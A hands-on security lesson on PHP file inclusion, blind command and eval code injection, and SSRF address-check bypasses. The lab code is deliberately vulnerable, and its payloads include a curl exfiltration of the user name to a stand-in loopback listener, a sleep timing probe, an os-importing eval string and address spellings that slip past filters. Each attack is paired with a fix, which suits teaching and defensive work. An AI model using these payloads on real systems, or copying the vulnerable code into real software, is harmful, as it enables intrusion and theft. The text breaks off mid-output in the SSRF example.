# Lesson 21.11: File inclusion, command and code injection

Module 21: Web and API security · about 105 minutes · status: reviewed · facts checked 2026-12-03

## Why this matters

On June 9, 2024, NVD published CVE-2024-4577 in PHP. On Windows, with Apache running PHP as a CGI program and certain code pages in use, Windows replaced some characters in the command line with look-alikes, and PHP read them as its own command-line options. A request could pass options to the PHP binary, reveal script source or run arbitrary PHP code. NVD and the PHP project scored it 9.8, its weakness is CWE-78, OS command injection, and CISA added it to the Known Exploited Vulnerabilities catalog three days later, on June 12, with known ransomware use. It was fixed in PHP 8.1.29, 8.2.20 and 8.3.8.

The PHP this lesson installs reports version 8.3.6, a number inside the affected range. Ubuntu's security tracker marks it not affected anyway, because the flaw is specific to Windows. A version number tells you where to look, not whether you're exposed. This lesson finishes the server-side injections that [Template, XML and object injection](21-10_template-and-xml-injection.md) (Lesson 21.10) began: PHP including the file a request names, a shell command and a Python expression built from input, and the address checks that try to stop server-side request forgery.

## Before you start

- Recall command injection from [Injection: when data becomes code](../08_Scripting_automation_and_version_control/08-05_injection.md) (Lesson 8.5), the import service and its blocklist from [CSRF and SSRF](21-05_csrf-and-ssrf.md) (Lesson 21.5), uploads and path traversal from [Uploads, traversal and deserialization](21-06_file-handling-flaws.md) (Lesson 21.6), and the firewall example from [Template, XML and object injection](21-10_template-and-xml-injection.md) (Lesson 21.10).
- A terminal: WSL2 Ubuntu 24.04 (or an Ubuntu 24.04 VM) as an ordinary user, with Python 3, curl and `ping`. The course's run used Python 3.12.3, curl 8.5.0 and PHP 8.3.6 on Ubuntu 24.04 under WSL2 on December 3, 2026. The formula, import service and firewall blocks were run again on January 1, 2027, with the same versions, in an Ubuntu 24.04 virtual machine that had no network besides loopback.
- PHP's command-line program, Ubuntu's `php-cli` package. The course's run used `php8.3-cli` 8.3.6-0ubuntu0.24.04.14. This command changes the system, so run it only in WSL2 or the lab guest. It asks for your sudo password and needs internet. It installs PHP 8.3 and no web server module, and the lesson runs PHP's built-in development server as your account on `127.0.0.1`. The package also turns on a systemd timer, `phpsessionclean.timer`, which deletes old PHP session files and touches nothing else.

**Linux**
```
# Install the PHP command line
sudo apt install php-cli
```

- For the firewall example only: ModSecurity and the Core Rule Set from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9). Without them, skip that one block.

The help pages, settings, uploads and tokens are made up, and secrets are labeled `FAKE`. Every payload that runs code only prints a marker line or your user name, and the "attacker's server" is a listener on your own loopback. Each service listens on `127.0.0.1` (one also on `::1`, IPv6 loopback) and stops at the end of its block. Work in `~/m21lab/include`.

You read Python in this lesson. [Reading Python and Bash scripts](../03_Linux_fundamentals/03-09_reading-python-and-bash-scripts.md) (Lesson 3.9) shows how.

## What you'll be able to do

- Read files and run code through PHP file inclusion, show why `allow_url_include` matters, and fix the include with an allowlist, keeping `open_basedir` as a safety net.
- Find blind command injection by timing and by an out-of-band request, and code injection through `eval()`, and fix both without a shell or an interpreter.
- Get past SSRF address checks with other spellings of an internal address, and build a check that resolves the name once, refuses addresses that aren't public and connects to the address it judged.
- Read what each attack leaves in the server's logs and in a web application firewall's audit log.

## File inclusion in PHP

### The problem

The portal's help pages are an old PHP site. Every link names the page to show, as in `index.php?page=pages/welcome.php`, and `index.php` includes whatever the link names. The site also has an `uploads` folder where researchers' notes land. Jordan Lee (`jlee`) wants the help site checked before it moves to a new server.

### Include runs what it reads

PHP's `include` reads a file and parses it as PHP. The manual describes it plainly: parsing drops out of PHP mode at the start of the included file, so text outside `<?php ... ?>` tags is sent as output, and code inside the tags runs. So including a plain text file prints it, and including a file that holds PHP code runs that code, whatever the file is called.

**Local file inclusion (LFI)** is a flaw where input chooses a file that the server includes and parses as code from its own disk, so an attacker reads files the site never meant to show and runs any code in a file they can get onto the server. CWE-98 covers the PHP form. LFI is more than path traversal, which [Uploads, traversal and deserialization](21-06_file-handling-flaws.md) (Lesson 21.6) taught: traversal reads a file, and inclusion runs it. CWE-98 notes that attackers look for files that already hold code they injected, such as an upload or a web server log that recorded a request.

PHP also has stream wrappers, names such as `php://` that `include` accepts in place of a path. `php://filter` reads a file through a conversion. With `convert.base64-encode`, the include gets Base64 text with no `<?php` in it, so nothing runs and the source code comes back intact, comments, passwords and all.

### Worked example: reading through the help page

The block makes the help site: two pages (`exports.php` keeps a FAKE database password in its code, as old sites do), a settings file outside the site, and the `index.php` above. In `found` mode it includes whatever `page` names; in `fixed` mode it looks the name up in a list. It starts PHP's development server twice: found on 21011, and fixed on 21012 with `open_basedir` set to the site folder. Each server writes its log to its own file. Then the block asks each for a normal page, the settings file and the Base64 of `exports.php`.

**Linux**

```bash
# Make the lab folder with the site, its pages and uploads, and a config folder, and move into it
mkdir -p ~/m21lab/include/site/pages ~/m21lab/include/site/uploads ~/m21lab/include/config && cd ~/m21lab/include
# Write the made-up settings file outside the site: a FAKE export token
printf '[portal]\nexport_token = FAKE-export-7f3a\n' > config/settings.ini
# Write the welcome page
printf '<h1>Welcome to the help pages</h1>\n' > site/pages/welcome.php
# Write the exports page, whose code holds a FAKE database password
printf '<?php $db_password = "FAKE-db-0042"; ?>\n<h1>Exporting a dataset</h1>\n' > site/pages/exports.php
# Write index.php: found includes whatever page names, fixed looks the name up in a list of known pages
cat > site/index.php <<'PHP'
<?php
// Made-up Northstar help pages (teaching only). NS_MODE=found or fixed.
$page = $_GET['page'] ?? 'pages/welcome.php';
if (getenv('NS_MODE') === 'fixed') {
    $pages = ['welcome' => 'welcome.php', 'exports' => 'exports.php'];
    if (!isset($pages[$page])) {
        http_response_code(404);
        exit("no such help page\n");
    }
    include __DIR__ . '/pages/' . $pages[$page];
} else {
    include $page;
}
PHP
# Write lab.sh: wait_port, call (curl to loopback with no proxy) and page PORT PAGE (one help page request, status after the body)
cat > lab.sh <<'SH'
# Helpers for this lesson: everything on 127.0.0.1.
wait_port() { for i in $(seq 50); do (echo > /dev/tcp/127.0.0.1/$1) 2>/dev/null && return; sleep 0.2; done; echo "port $1 not ready"; }
call() { curl --noproxy '*' -s -m 10 "$@"; }
page() { call -G --data-urlencode "page=$2" -w " [%{http_code}]\n" "http://127.0.0.1:$1/index.php"; }
SH
# Load the helpers into this shell
. ./lab.sh
# Start the found site on 21011 in the background, its log going to found-php.log
NS_MODE=found php -S 127.0.0.1:21011 -t site > found-php.log 2>&1 & FOUND=$!
# Start the fixed site on 21012 with open_basedir limited to the site folder, its log going to fixed-php.log
NS_MODE=fixed php -d open_basedir="$PWD/site" -S 127.0.0.1:21012 -t site > fixed-php.log 2>&1 & FIXED=$!
# Wait until both answer
wait_port 21011; wait_port 21012
# Ask the found site for a normal page, the settings file and the exports page through the Base64 filter
for p in pages/welcome.php ../config/settings.ini php://filter/convert.base64-encode/resource=pages/exports.php; do page 21011 "$p"; done
# Ask the fixed site for its normal page and the same two attacks
for p in welcome ../config/settings.ini php://filter/convert.base64-encode/resource=pages/exports.php; do page 21012 "$p"; done
# Save the found site's Base64 answer for exports.php to exports.b64
call -G --data-urlencode 'page=php://filter/convert.base64-encode/resource=pages/exports.php' http://127.0.0.1:21011/index.php > exports.b64
# Stop both servers and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
# Decode the saved answer
base64 -d exports.b64
```

```text
<h1>Welcome to the help pages</h1>
 [200]
[portal]
export_token = FAKE-export-7f3a
 [200]
PD9waHAgJGRiX3Bhc3N3b3JkID0gIkZBS0UtZGItMDA0MiI7ID8+CjxoMT5FeHBvcnRpbmcgYSBkYXRhc2V0PC9oMT4K [200]
<h1>Welcome to the help pages</h1>
 [200]
no such help page
 [404]
no such help page
 [404]
<?php $db_password = "FAKE-db-0042"; ?>
<h1>Exporting a dataset</h1>
```

The found site sent the welcome page, then the settings file from outside the site, then a block of Base64. Decoded, it is the source of `exports.php`, including the `<?php` line with the database password, which including the page directly would have run and hidden. The fixed site served its welcome page and answered both attacks with 404, because neither is a page name on its list.

### From reading files to running code

Reading is half of it. If an attacker can put PHP code in any file the include can reach, LFI runs it. Uploads are the classic route: the site lets researchers upload notes, and a note can hold a `<?php` tag. [Uploads, traversal and deserialization](21-06_file-handling-flaws.md) (Lesson 21.6) fixed uploads by storing files under generated names and serving them as downloads, and that fix assumed nothing would ever include an upload. Here something does.

**Remote file inclusion (RFI)** is a flaw where input makes the server include a file from a URL, so code hosted by the attacker runs on the server. PHP blocks it by default: `allow_url_include`, which the manual lists as off by default and deprecated as of PHP 7.4.0, decides whether `include` may open URLs. CWE-98 notes that keeping it off stops RFI and not LFI.

### Worked example: an uploaded note, and a remote file

The block writes a note in `uploads` that holds one line of PHP, standing for a file uploaded through a flaw like [Uploads, traversal and deserialization](21-06_file-handling-flaws.md) (Lesson 21.6)'s, and a "remote" PHP file served by a listener on 21019 that stands for the attacker's server. It includes both through the found site, then repeats the remote include on a third copy started with `allow_url_include=1`, then tries the note on the fixed site. Last, it shows every warning the servers logged and every request the listener received.

**Linux**

```bash
# Work in the lab folder and load the helpers, with an attacker folder for the listener
cd ~/m21lab/include && . ./lab.sh && mkdir -p attacker
# Write an uploaded note whose second part is PHP that prints a marker line
printf 'Meeting notes. <?php echo "MARKER: an uploaded note ran as PHP\\n"; ?>\n' > site/uploads/note.txt
# Write the attacker's remote file: PHP that prints a marker line
printf '<?php echo "MARKER: a remote file ran as PHP\\n"; ?>\n' > attacker/remote.txt
# Start the stand-in attacker server on 21019, logging every request to listener.log
python3 -m http.server 21019 --bind 127.0.0.1 --directory attacker > listener.log 2>&1 & LISTEN=$!
# Start the found site on 21011 in the background, its log going to found-php.log
NS_MODE=found php -S 127.0.0.1:21011 -t site > found-php.log 2>&1 & FOUND=$!
# Start a copy of the found site on 21013 with allow_url_include turned on, its log going to url-php.log
NS_MODE=found php -d allow_url_include=1 -S 127.0.0.1:21013 -t site > url-php.log 2>&1 & URL=$!
# Start the fixed site on 21012, its log going to fixed-php.log
NS_MODE=fixed php -d open_basedir="$PWD/site" -S 127.0.0.1:21012 -t site > fixed-php.log 2>&1 & FIXED=$!
# Wait until all four answer
wait_port 21019; wait_port 21011; wait_port 21013; wait_port 21012
# On the found site: the uploaded note, then the remote file
page 21011 uploads/note.txt; page 21011 http://127.0.0.1:21019/remote.txt
# On the copy with allow_url_include on: the remote file
page 21013 http://127.0.0.1:21019/remote.txt
# On the fixed site: the uploaded note
page 21012 uploads/note.txt
# Stop everything and wait for it to exit
kill $LISTEN $FOUND $URL $FIXED; wait 2>/dev/null
# Show the warnings the three PHP servers logged, with your home folder shortened to ~ and the date cut off
grep -h Warning found-php.log url-php.log fixed-php.log | sed -e "s#$HOME#~#g" -e 's/^\[[^]]*\] //'
# Show what the listener received
echo '--- listener.log:'; cut -d' ' -f6- listener.log
```

```text
Meeting notes. MARKER: an uploaded note ran as PHP
 [200]
 [200]
MARKER: a remote file ran as PHP
 [200]
no such help page
 [404]
PHP Warning:  include(): http:// wrapper is disabled in the server configuration by allow_url_include=0 in ~/m21lab/include/site/index.php on line 12
PHP Warning:  include(http://127.0.0.1:21019/remote.txt): Failed to open stream: no suitable wrapper could be found in ~/m21lab/include/site/index.php on line 12
PHP Warning:  include(): Failed opening 'http://127.0.0.1:21019/remote.txt' for inclusion (include_path='.:/usr/share/php') in ~/m21lab/include/site/index.php on line 12
--- listener.log:
"GET /remote.txt HTTP/1.1" 200 -
```

The uploaded note ran: its plain text was printed, and its PHP printed the marker. On the found site the remote file produced an empty page, and the log says why: the `http://` wrapper is disabled by `allow_url_include=0`, so the include failed with three warnings. The copy with `allow_url_include=1` fetched `remote.txt` from the listener and ran it, and the listener's one request is that fetch. The fixed site answered the note with 404.

Notice where the evidence is. Every request to the found site got status 200, success or failure, and the warnings went to the server's log, not into the page. A reviewer reading responses would miss all of it.

### Fixing it

The fixed site never passes input to `include`. It looks the name up in a list of known pages and includes a path the code built, so `../config/settings.ini`, `php://filter` and `uploads/note.txt` are all just unknown names and get a 404. That is the fix: input chooses from a list and never names a file. Keep `allow_url_include` off, as Ubuntu ships it. `open_basedir` limits the files PHP may open to the directory trees you name, and the manual calls it "an extra safety net" that can't be relied on when security is needed. Try it Part 1 shows why: the note sits inside the site folder.

On the defender's side, the PHP server logged every request with the full `page` value, and failed includes left warnings naming the file and wrapper. A `page` value with `../`, `php://` or `http://` is an attack, never a typo. The listener's log is what the attacker sees: one request for `remote.txt` from your server, from the one copy that was allowed to make it.

### Check your understanding

1. The found site returned `settings.ini` as text. Why didn't PHP refuse it for not being a `.php` file?
2. Why did `php://filter/convert.base64-encode` show the database password, when including `exports.php` directly wouldn't?
3. `allow_url_include` was off on the found site. Which of this section's attacks did that stop, and which did it not?

## Command and code injection to code execution

### The problem

The portal's diagnostics service has two helpers that support staff like. One checks whether a lab host answers a ping and says only yes or no. The other previews a computed column for a dataset, such as `rows*2`, by evaluating the formula the user types. [Injection: when data becomes code](../08_Scripting_automation_and_version_control/08-05_injection.md) (Lesson 8.5) fixed a lookup helper that printed its command's output. These two print nothing useful back, and Joe Doe (`jdoe`) takes that to mean they're harmless.

### Blind command injection

The ping helper builds a shell command out of the host it's given, as the found lookup helper in [Injection: when data becomes code](../08_Scripting_automation_and_version_control/08-05_injection.md) (Lesson 8.5) did. The difference is what comes back: the answer is only `reachable: true` or `false`, so output from an injected command never reaches the attacker. **Blind command injection** is command injection whose output never comes back in the response, so the attacker confirms it by a side effect instead: a delay they cause, or a request the injected command makes to a server they control. A `sleep 3` that makes the answer three seconds late proves the command ran. A `curl` to the attacker's server carries data out in the URL, the same out-of-band idea you met with XML in the previous lesson.

### Worked example: a ping that waits, and a ping that calls out

The block writes `diag_app.py`, the made-up diagnostics service in `found` or `fixed` mode. It logs every request's query to `MODE-diag.log`. It starts found on 21014 and fixed on 21015, and the listener on 21019 again, then sends each service three hosts: an ordinary address, one with `; sleep 3` added, and one with a `curl` that puts the server's user name in a URL. The number after each answer is curl's total time in seconds.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/include && . ./lab.sh
# Write diag_app.py: the made-up ping and formula preview helpers, as found or fixed
cat > diag_app.py <<'PY'
"""Made-up Northstar diagnostics for Lesson 21.11 (teaching only; listens on 127.0.0.1).
Usage: python3 diag_app.py found|fixed PORT
GET /api/ping?host=H says whether H answers one ping. GET /api/preview?expr=E previews a formula over rows (48211)."""
import ast, ipaddress, json, math, operator, subprocess, sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlsplit

MODE, PORT = sys.argv[1], int(sys.argv[2])
LOG = open(MODE + '-diag.log', 'a', buffering=1)
OPS = {ast.Add: operator.add, ast.Sub: operator.sub, ast.Mult: operator.mul, ast.Div: operator.truediv}
SIGNS = {ast.USub: operator.neg, ast.UAdd: operator.pos}


def safe_eval(node, names):
    """Numbers, the names given, and + - * / only. Anything else raises ValueError."""
    if isinstance(node, ast.Expression):
        return safe_eval(node.body, names)
    if isinstance(node, ast.Constant) and type(node.value) in (int, float):
        return node.value
    if isinstance(node, ast.Name) and node.id in names:
        return names[node.id]
    if isinstance(node, ast.BinOp) and type(node.op) in OPS:
        return OPS[type(node.op)](safe_eval(node.left, names), safe_eval(node.right, names))
    if isinstance(node, ast.UnaryOp) and type(node.op) in SIGNS:
        return SIGNS[type(node.op)](safe_eval(node.operand, names))
    raise ValueError('only numbers, rows and + - * / are allowed')


class Diag(BaseHTTPRequestHandler):
    server_version, sys_version = 'northstar', ''

    def log_message(self, *args):
        pass

    def reply(self, status, body):
        data = json.dumps(body).encode()
        self.send_response(status)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        url = urlsplit(self.path)
        q = {k: v[0] for k, v in parse_qs(url.query).items()}
        LOG.write(json.dumps({'mode': MODE, 'path': url.path, 'query': q}) + '\n')
        if url.path == '/api/ping':
            host = q.get('host', '')
            if MODE == 'fixed':
                try:
                    ipaddress.ip_address(host)
                except ValueError:
                    return self.reply(400, {'error': 'refused: host must be an IP address'})
                done = subprocess.run(['ping', '-c', '1', '-W', '1', host], capture_output=True)
            else:
                done = subprocess.run('ping -c 1 -W 1 ' + host, shell=True, capture_output=True)
            return self.reply(200, {'reachable': done.returncode == 0})
        if url.path == '/api/preview':
            expr = q.get('expr', '')
            try:
                if MODE == 'fixed':
                    value = safe_eval(ast.parse(expr.strip(), mode='eval'), {'rows': 48211})
                    if not math.isfinite(value):
                        raise ValueError('the result is not a finite number')
                else:
                    value = eval(expr, {'rows': 48211})
            except Exception as e:
                return self.reply(400, {'error': '%s: %s' % (type(e).__name__, e)})
            return self.reply(200, {'expr': expr, 'value': value})
        self.reply(404, {'error': 'no such route'})


ThreadingHTTPServer(('127.0.0.1', PORT), Diag).serve_forever()
PY
# Start the listener on 21019 again, logging to listener.log
python3 -m http.server 21019 --bind 127.0.0.1 --directory attacker > listener.log 2>&1 & LISTEN=$!
# Start the found service on 21014 in the background
python3 diag_app.py found 21014 & FOUND=$!
# Start the fixed service on 21015 in the background
python3 diag_app.py fixed 21015 & FIXED=$!
# Wait until all three answer
wait_port 21019; wait_port 21014; wait_port 21015
# For each port: an ordinary host, a host with a 3-second sleep added, and a host with a curl to the listener carrying the user name
for p in 21014 21015; do echo "--- port $p"; for h in '127.0.0.1' '127.0.0.1; sleep 3' '127.0.0.1; curl -s "http://127.0.0.1:21019/?u=$(id -un)"'; do call -G --data-urlencode "host=$h" -w ' %{time_total}\n' http://127.0.0.1:$p/api/ping; done; done
# Stop all three and wait for them to exit
kill $LISTEN $FOUND $FIXED; wait 2>/dev/null
# Show what the listener received
echo '--- listener.log:'; cut -d' ' -f6- listener.log
# Show what the found service logged for the last host
echo '--- found-diag.log:'; tail -n 1 found-diag.log
```

```text
--- port 21014
{"reachable": true} 0.002808
{"reachable": true} 3.003688
{"reachable": true} 0.008547
--- port 21015
{"reachable": true} 0.002064
{"error": "refused: host must be an IP address"} 0.000809
{"error": "refused: host must be an IP address"} 0.000727
--- listener.log:
"GET /?u=learner HTTP/1.1" 200 -
--- found-diag.log:
{"mode": "found", "path": "/api/ping", "query": {"host": "127.0.0.1; curl -s \"http://127.0.0.1:21019/?u=$(id -un)\""}}
```

The ordinary host took about two milliseconds on both services. On the found service, `; sleep 3` made the answer take three seconds, and the curl host made the listener receive `/?u=learner`: the server's user name, carried out in a URL. Both answers still said `reachable: true`, so a tester reading only responses would see nothing wrong. The fixed service refused both hosts at once, because neither is an IP address. The found service's log line holds the whole payload, quotes and `$(id -un)` included.

### Code injection

The formula preview uses Python's `eval()`, which runs a string as a Python expression. Anything Python can do in one expression, it does. **Code injection** is a flaw where input becomes part of code that the application's own interpreter runs, such as a string passed to `eval()`, so the attacker writes program code in the application's language instead of shell commands. CWE-94 names it, and its own Python example is an `eval()` that reads numbers and gets `__import__('subprocess')` instead. Removing names from `eval()`'s globals doesn't save it: Python adds the built-in functions, `__import__` among them, to any globals dictionary that lacks them.

### Worked example: a formula that imports os

The block sends each service four formulas: two ordinary ones, `rows*2` and `-rows`, one whose result is too big for a Python decimal number, `1e308*10`, and one that imports `os` and runs `id -un`. The fixed mode parses the formula with `ast.parse` and walks the tree itself, allowing only numbers, the name `rows`, the four arithmetic operators and a plus or minus sign in front. The number after each answer is the HTTP status.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/include && . ./lab.sh
# Start the found service on 21014 in the background
python3 diag_app.py found 21014 & FOUND=$!
# Start the fixed service on 21015 in the background
python3 diag_app.py fixed 21015 & FIXED=$!
# Wait until both answer
wait_port 21014; wait_port 21015
# For each port, preview two ordinary formulas, one whose result is too big, and one that imports os and runs id -un, with the status after each answer
for p in 21014 21015; do echo "--- port $p"; for e in 'rows*2' '-rows' '1e308*10' "__import__('os').popen('id -un').read()"; do call -G --data-urlencode "expr=$e" -w ' %{http_code}\n' http://127.0.0.1:$p/api/preview; done; done
# Stop both and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
```

```text
--- port 21014
{"expr": "rows*2", "value": 96422} 200
{"expr": "-rows", "value": -48211} 200
{"expr": "1e308*10", "value": Infinity} 200
{"expr": "__import__('os').popen('id -un').read()", "value": "learner\n"} 200
--- port 21015
{"expr": "rows*2", "value": 96422} 200
{"expr": "-rows", "value": -48211} 200
{"error": "ValueError: the result is not a finite number"} 400
{"error": "ValueError: only numbers, rows and + - * / are allowed"} 400
```

The ordinary formulas gave 96422 and -48211 on both. A repair has to keep serving honest users, so test it with honest input too, not only with the attack. `1e308*10` overflows to infinity. The found service answered `Infinity` with status 200, which isn't valid JSON, and the fixed one refused it with status 400. On the found service the last formula imported `os`, ran `id -un` and returned `learner` as the formula's value. The fixed service's walker refused it with its own message and ran none of it.

### Fixing both

[Injection: when data becomes code](../08_Scripting_automation_and_version_control/08-05_injection.md) (Lesson 8.5)'s rule holds for the ping: no shell. The fixed mode passes `ping` its arguments as a list, which Python's `subprocess` documentation says lets the module handle escaping, and it first checks that the host is an IP address with the `ipaddress` module, which also stops a host that starts with `-` from becoming a `ping` option. A delay or a callback that comes back means there's still a shell somewhere.

For formulas, the fix is to stop running code. Parse the input and allow only the operations the feature needs, as `safe_eval` does: the tree for `__import__('os')` holds a function call, and the walker refuses anything that isn't a number, `rows` or arithmetic. Don't reach for `ast.literal_eval` here. It doesn't accept operators, and Python's documentation says it can still exhaust memory or the stack on crafted input and doesn't recommend it for untrusted data.

Both flaws leave the same trace in the found service's log: the full payload, in a field that should hold an address or a formula. The process view is the other witness. Command injection shows up as the web service starting a shell, and then `sleep`, `curl` or whatever came after the separator. A web application that starts `sh` is worth an alert on its own.

### Check your understanding

4. The ping helper only ever answers `reachable: true` or `false`. How did the timing results and the listener prove the injection anyway?
5. The fixed ping checks the host with `ipaddress` and passes a list to `subprocess`. Which of the two stops the `sleep` payload, and why keep both?
6. A developer believes `eval(expr, {'rows': 48211})` sandboxes the formula. Explain how it can still import `os`.

## SSRF filter bypasses

### The problem

[CSRF and SSRF](21-05_csrf-and-ssrf.md) (Lesson 21.5) showed a blocklist that searched the URL for `127.0.0.1` and `localhost` falling to `127.1` and `2130706433`. Joe has since improved it: the import service now parses the URL and refuses a host that is `localhost`, `::1`, or starts with `127.`. A second draft goes further and resolves the name, refusing any address that the `ipaddress` module calls loopback. Jordan wants both tested before either ships.

### One address, many spellings

An address check compares text or numbers; the connection goes wherever the operating system decides those mean. The C library's address parser, which Python uses when it connects, reads more forms than the dotted decimal people write: hexadecimal `0x7f000001`, octal `0177.0.0.1` with a leading zero, and the shortened forms you saw in [CSRF and SSRF](21-05_csrf-and-ssrf.md) (Lesson 21.5). IPv6 adds more. `::1` is IPv6 loopback, and `::ffff:127.0.0.1` is an **IPv4-mapped IPv6 address**: an IPv6 address in `::ffff:0:0/96` that stands for the IPv4 address in its last 32 bits, so a dual-stack program connecting to it reaches the IPv4 address. And on Linux, a connection to `0.0.0.0`, the "unspecified" address, goes to the local host. Every spelling that a check doesn't normalize is a way past it.

![Six spellings of a local address (hexadecimal, octal, shortened forms, ::1, the IPv4-mapped ::ffff:127.0.0.1 and 0.0.0.0 on Linux) can pass a check that compares text, while the connection goes where the operating system's parser says: the local host. Every spelling the check does not normalize is a way past it.](assets/21-11-many-spellings.svg)

### Worked example: six spellings, three checks

The block writes `fetch_app.py`. It holds the import service in one of three modes, `blocklist`, `loopback` or `fixed`, on 21016, and a made-up internal admin service on port 21018 of both `127.0.0.1` and `::1`. For each mode it asks the import service to fetch the internal service by six spellings, with each answer cut to 80 characters. The service also keeps its own log, `MODE-fetch.log`, with one line per request. The block after the next section reads it.

The block needs IPv6 loopback, `::1`. Without it the service stops at once and the block prints `port 21016 not ready`. An interrupted run can leave a copy behind that holds the ports: stop yours with `pkill -f fetch_app.py` and `pkill -f standins.py`.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/include && . ./lab.sh
# Write fetch_app.py: the made-up import service with three address checks, and an internal service on 127.0.0.1 and ::1
cat > fetch_app.py <<'PY'
"""Made-up Northstar import service for Lesson 21.11 (teaching only).
Usage: python3 fetch_app.py blocklist|loopback|fixed PORT   GET /api/import?url=U fetches U and returns the first 100 bytes.
Also runs a made-up internal admin service on 127.0.0.1 and ::1, port 21018.
Writes one line per request to MODE-fetch.log: the URL and the decision, never what was fetched."""
import datetime, http.client, ipaddress, json, socket, sys, threading, time, urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer, ThreadingHTTPServer
from urllib.parse import parse_qs, urlsplit

MODE, PORT = sys.argv[1], int(sys.argv[2])
LOG = open(MODE + '-fetch.log', 'a', buffering=1)
NAT64 = ipaddress.ip_network('64:ff9b::/96')
LIMIT = 5   # seconds for the connection, and again for everything after it


class Internal(BaseHTTPRequestHandler):
    def do_GET(self):
        body = b'{"service": "internal admin (made up)", "token": "FAKE-internal-0001"}'
        self.send_response(200)
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass


class Internal6(HTTPServer):
    address_family = socket.AF_INET6


class Stop(Exception):
    """A failure this program words itself, so the text is safe to log and to send."""


def inside(addr):
    """The IPv4 address an IPv6 address carries, if it is IPv4-mapped or in 64:ff9b::/96. Otherwise the address itself."""
    if addr.version == 6 and addr.ipv4_mapped:
        return addr.ipv4_mapped
    if addr.version == 6 and addr in NAT64:
        return ipaddress.ip_address(int(addr) & 0xffffffff)
    return addr


def is_public(addr):
    """is_global alone lets multicast, reserved and old site-local addresses through."""
    special = addr.is_multicast or addr.is_reserved or getattr(addr, 'is_site_local', False)
    return addr.is_global and not special


def check(parts):
    """Returns (reason to refuse, None) or (None, address to connect to). Looks the name up at most once."""
    host = parts.hostname or ''
    if MODE == 'blocklist':
        if host == 'localhost' or host == '::1' or host.startswith('127.'):
            return 'blocked address', None
        return None, None
    if MODE == 'fixed' and parts.scheme != 'http':
        return 'only http:// addresses are supported', None
    answers = [info[4][0] for info in socket.getaddrinfo(host, None, proto=socket.IPPROTO_TCP)]
    for answer in answers:
        addr = ipaddress.ip_address(answer)
        if MODE == 'loopback' and addr.is_loopback:
            return 'loopback address %s' % addr, None
        if MODE == 'fixed' and not is_public(inside(addr)):
            return 'not a public address: %s' % inside(addr), None
    return None, answers[0] if MODE == 'fixed' else None


def fetch(url, parts, address):
    if MODE != 'fixed':
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        return opener.open(url, timeout=5).read(100).decode('utf-8', 'replace')
    # fixed: connect to the address that was checked, with no second lookup, and follow no redirects
    conn = http.client.HTTPConnection(address, 80 if parts.port is None else parts.port, timeout=LIMIT)
    target = (parts.path or '/') + ('?' + parts.query if parts.query else '')
    conn.connect()
    # timeout counts for each read, so a server that sends slowly needs a limit on the whole answer
    start, cut = time.monotonic(), threading.Timer(LIMIT, conn.sock.shutdown, [socket.SHUT_RDWR])
    cut.start()
    try:
        conn.request('GET', target, headers={'Host': parts.netloc.rpartition('@')[2]})
        resp = conn.getresponse()
        if resp.status != 200:
            redirect = '; redirects are not followed' if 300 <= resp.status <= 399 else ''
            raise Stop('status %d%s' % (resp.status, redirect))
        return resp.read(100).decode('utf-8', 'replace')
    finally:
        cut.cancel()
        if time.monotonic() - start >= LIMIT:
            raise Stop('no complete answer within %d seconds' % LIMIT)


class Importer(BaseHTTPRequestHandler):
    def do_GET(self):
        url = parse_qs(urlsplit(self.path).query).get('url', [''])[0]
        address = None
        try:
            parts = urlsplit(url)
            reason, address = check(parts)
            answer = {'refused': reason} if reason else {'imported': fetch(url, parts, address)}
        except Stop as e:
            reason, answer = str(e), {'failed': str(e)}
        except Exception as e:
            # log and answer only the kind of error: its text can quote what the other server sent
            reason, answer = type(e).__name__, {'failed': type(e).__name__}
        LOG.write(json.dumps({'time': datetime.datetime.now().astimezone().isoformat(timespec='seconds'),
                              'client': self.client_address[0], 'url': url, 'decision': list(answer)[0],
                              'reason': reason, 'address': address}) + '\n')
        data = json.dumps(answer).encode()
        self.send_response(200)
        self.send_header('Content-Length', str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def log_message(self, *args):
        pass


for server in (HTTPServer(('127.0.0.1', 21018), Internal), Internal6(('::1', 21018), Internal)):
    threading.Thread(target=server.serve_forever, daemon=True).start()
ThreadingHTTPServer(('127.0.0.1', PORT), Importer).serve_forever()
PY
# For each mode:
for mode in blocklist loopback fixed; do
  # print the mode
  echo "--- mode $mode"
  # start the import service in that mode in the background
  python3 fetch_app.py $mode 21016 & APP=$!
  # wait until the import service and the internal service answer
  wait_port 21016; wait_port 21018
  # ask it to fetch the internal service by six spellings, printing each spelling and the answer
  for u in http://127.0.0.1:21018/ http://0x7f000001:21018/ http://0177.0.0.1:21018/ 'http://[::1]:21018/' 'http://[::ffff:127.0.0.1]:21018/' http://0.0.0.0:21018/; do printf '%-34s ' "$u"; call -G --data-urlencode "url=$u" http://127.0.0.1:21016/api/import | cut -c1-80; done
  # stop the service and wait for it to exit
  kill $APP; wait 2>/dev/null
done
```

```text
--- mode blocklist
http://127.0.0.1:21018/            {"refused": "blocked address"}
http://0x7f000001:21018/           {"imported": "{\"service\": \"internal admin (made up)\", \"token\": \"FAKE-inte
http://0177.0.0.1:21018/           {"imported": "{\"service\": \"internal admin (made up)\", \"token\": \"FAKE-inte
http://[::1]:21018/                {"refused": "blocked address"}
http://[::ffff:127.0.0.1]:21018/   {"imported": "{\"service\": \"internal admin (made up)\", \"token\": \"FAKE-inte
http://0.0.0.0:21018/              {"imported": "{\"service\": \"internal admin (made up)\", \"token\": \"FAKE-inte
--- mode loopback
http://127.0.0.1:21018/            {"refused": "loopback address 127.0.0.1"}
http://0x7f000001:21018/           {"refused": "loopback address 127.0.0.1"}
http://0177.0.0.1:21018/           {"refused": "loopback address 127.0.0.1"}
http://[::1]:21018/                {"refused": "loopback address ::1"}
